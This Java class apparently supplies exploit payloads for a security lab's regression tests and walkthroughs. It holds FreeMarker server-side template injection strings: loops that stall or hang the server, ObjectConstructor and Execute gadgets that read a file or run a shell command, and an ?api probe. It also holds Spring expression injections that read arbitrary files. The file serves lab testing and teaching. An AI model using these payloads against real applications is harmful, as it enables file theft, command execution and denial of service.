package com.nexaflow.worker.labs;

import java.nio.file.Path;

/** Exploit payloads used by the regression tests (the same ones the walkthroughs use). */
public final class Payloads {
    private Payloads() {}

    /**
     * SSTI-05: a bounded delay written in plain FreeMarker (no Java escape). 169 million empty loop
     * iterations at 13 000 x 13 000: about 6.4 s in the hardened container at --cpus 0.5
     * (C1 JIT, as the executor runs), well inside the 12 s export budget. See the lab walkthrough.
     */
    public static final String EXPORT_DELAY = "<#list 1..13000 as a><#list 1..13000 as b></#list></#list>";

    /** SSTI-05 / SSTI-06: a loop that never finishes within any budget. */
    public static final String ENDLESS_LOOP = "<#list 1..2147483647 as a><#list 1..2147483647 as b></#list></#list>";

    /** SSTI-06: instantiate ObjectConstructor with ?new, then read a file through java.util.Scanner. */
    public static String objectConstructor(Path file) {
        return "<#assign oc=\"freemarker.template.utility.ObjectConstructor\"?new()>"
                + "${oc(\"java.util.Scanner\", oc(\"java.io.File\", \"" + file + "\")).next()}";
    }

    /** SSTI-06: the classic Execute route (runs a program; the lab's objective does not need it). */
    public static String execute(Path file) {
        return "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"cat " + file + "\")}";
    }

    /** SSTI-06: ?api exposes the Java API of a wrapped value. */
    public static final String API_PROBE = "${customer?api.getClass().getName()}";

    /** CI-04: SpEL type references reach the Java runtime. */
    public static String springTypeReference(Path file) {
        return "T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('" + file + "'))";
    }

    /** CI-04: the same through a constructor. */
    public static String springConstructor(Path file) {
        return "new java.util.Scanner(new java.io.File('" + file + "')).next()";
    }
}
